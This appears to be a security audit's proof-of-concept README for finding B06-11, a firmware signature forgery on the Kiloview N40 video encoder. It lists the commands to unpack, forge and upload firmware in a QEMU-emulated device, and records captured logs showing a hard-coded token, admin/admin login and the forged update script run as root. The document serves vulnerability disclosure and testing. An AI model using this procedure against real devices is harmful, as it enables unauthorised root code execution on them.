# PoC — Kiloview N40 firmware "signature" forgery (B06-11)

Everything below runs on the audit host against the firmware file (read-only) and against a QEMU guest.
Nothing is sent to a real device. The guest's port 80 is forwarded to 127.0.0.1 only and `restrict=on`
keeps the guest off the real network.

## 1. Unpack the vendor image

```sh
FW=firmware-N40-kiloview-3.10.0012.0315-20261109.bin
python3 -I poc/unpack_firmware.py $FW /tmp/b0611
# -> /tmp/b0611/{header.txt, update.sh, *.checksum, rootfs.tar.gz, boot.tar.gz, boot/*, initramfs.cpio}
```

## 2. Forge images offline (Python standard library only)

```sh
python3 -I poc/forge_firmware.py $FW /tmp/b0611/forged
# c_forged.bin            valid attacker-computed SIGN, payload = tar with a harmless marker update.sh
# a_wrong_sign.bin        control: same payload, SIGN = 000...0
# b_header_injection.bin  control: SIGN = 000...0 + one shell line inside the header
```

## 3. Vendor `kilofirm` under qemu-user (Level 2)

```sh
python3 -I poc/extract_initramfs.py /tmp/b0611/initramfs.cpio /tmp/b0611/emu/initrd_root
ln -s ../forged /tmp/b0611/emu/forged
ln -s $PWD/$FW /tmp/b0611/emu/orig.bin
bash poc/kilofirm_evidence.sh /tmp/b0611/emu kilofirm_evidence.log     # compare with poc/kilofirm_evidence.log
```

## 4. Emulated device (Level 1, full system; needs qemu-system-arm, mkfs.ext4, debugfs, tar, ~3 GiB scratch)

```sh
python3 -I poc/build_e2e_disk.py /tmp/b0611/boot.tar.gz /tmp/b0611/rootfs.tar.gz /tmp/b0611/e2e
cp --sparse=always /tmp/b0611/e2e/disk_base.img /tmp/b0611/e2e/disk.img
bash poc/e2e_boot.sh /tmp/b0611/e2e /tmp/b0611/e2e/disk.img 45165 420 web_boot_console.log &   # boots to the web UI in ~2-3 min
bash poc/e2e_web_poc.sh 127.0.0.1:45165 EMU-N40-000001 /tmp/b0611/forged/c_forged.bin        # the guest then reboots -> QEMU exits
bash poc/e2e_boot.sh /tmp/b0611/e2e /tmp/b0611/e2e/disk.img 45166 240 update_boot_console.log # vendor /init processes the upload
```

`EMU-N40-000001` is the serial number written to the boot partition of a fresh emulated disk. Variant without
the web step (any file that reaches the update partition, e.g. OTA/recovery media):

```sh
cp --sparse=always /tmp/b0611/e2e/disk_base.img /tmp/b0611/e2e/disk3.img
python3 -I poc/e2e_put_update_files.py put /tmp/b0611/e2e/disk3.img /tmp/b0611/forged/a_wrong_sign.bin \
    /tmp/b0611/forged/b_header_injection.bin /tmp/b0611/forged/c_forged.bin
bash poc/e2e_boot.sh /tmp/b0611/e2e /tmp/b0611/e2e/disk3.img 45164 240 direct_boot_console.log
python3 -I poc/e2e_put_update_files.py logs /tmp/b0611/e2e/disk3.img device_logs    # process-firmware logs from p3
```

## Captured evidence (real output of the runs reported in README.md)

| File | Content |
|---|---|
| `kilofirm_evidence.log` | static facts about the vendor `kilofirm` + the same binary under qemu-arm (image 3) |
| `e2e_web_poc.log` | HTTP exchange with the emulated device: no token refused, hard-coded token accepted, admin/admin, upload accepted (image 4) |
| `e2e_web_boot_console.log` | serial console of the boot in which the web PoC ran: vendor rootfs up to the login prompt, then `Rebooting... reboot: Restarting system` right after the accepted upload |
| `e2e_update_boot_console.log` | serial console of the boot after the upload: vendor `/init` runs the forged `update.sh` as root |
| `e2e_direct_boot_console.log` | serial console with the two controls and the forged image on the update partition (image 5) |
| `e2e_device_logs/*.log` | `process-firmware` logs the vendor `/init` wrote to the emulated log partition (p3) |

Guest timestamps start at 1970-01-01 because the emulated device has no RTC/NTP.
